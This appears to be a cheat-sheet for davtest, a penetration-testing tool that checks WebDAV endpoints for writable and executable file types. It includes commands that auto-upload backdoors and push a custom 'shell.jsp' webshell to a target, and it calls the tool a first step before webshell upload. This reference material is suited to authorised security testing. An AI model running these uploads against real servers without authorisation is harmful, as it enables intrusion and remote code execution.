# Introduction
+ davtest is a Perl tool that tests whether a server has WebDAV enabled and what file types it will accept.
+ It uploads test files of various extensions (txt, php, jsp, asp...) and reports which write and execute.
+ Often the first step before uploading a webshell to a DAV-endpoint.

# Commands
1. **Test WebDAV on a URL:**
```bash
$ davtest -url http://target.com/webdav
```

2. **Automatically upload a backdoor with =-sendbd=:**
```bash
$ davtest -url http://target.com/webdav -sendbd auto
```

+ `auto` lets DAVTest pick a backdoor matching the server language it found works.

3. **Upload your own file with =-uploadfile=:**
```bash
$ davtest -url http://target.com/webdav -uploadfile shell.jsp -uploadloc test.jsp
```

4. **Clean up all test files with =-cleanup=:**
```bash
$ davtest -url http://target.com/webdav -cleanup
```

5. **Authenticate with credentials:**
```bash
$ davtest -url http://target.com/webdav -auth user:password
```

# Options
+ *-url <u>*         : URL of the DAV-enabled path to test.
+ *-sendbd <auto|.*> : upload a backdoor after the content test finds an executable extension.
+ *-uploadfile <f>*  : upload a specific local file to the target.
+ *-uploadloc <n>*   : remote filename to use for `-uploadfile`.
+ *-cleanup*         : delete all the test files davtest created.
+ *-auth <u:p>*      : HTTP basic authentication credentials.

## Notes
+ On Kali: `apt install davtest`.
+ On Arch: `yay -S davtest` (AUR); it sits with the `cadaver` WebDAV client family.
+ Always run `-cleanup` at the end of an engagement review so no stray test files are left behind.
+ `davtest` tells you what's writable; `cadaver` then gives an interactive shell-like DAV session.
+ Pair with a PROPFIND/PUT check first — read-only WebDAV is common and useless for code execution.
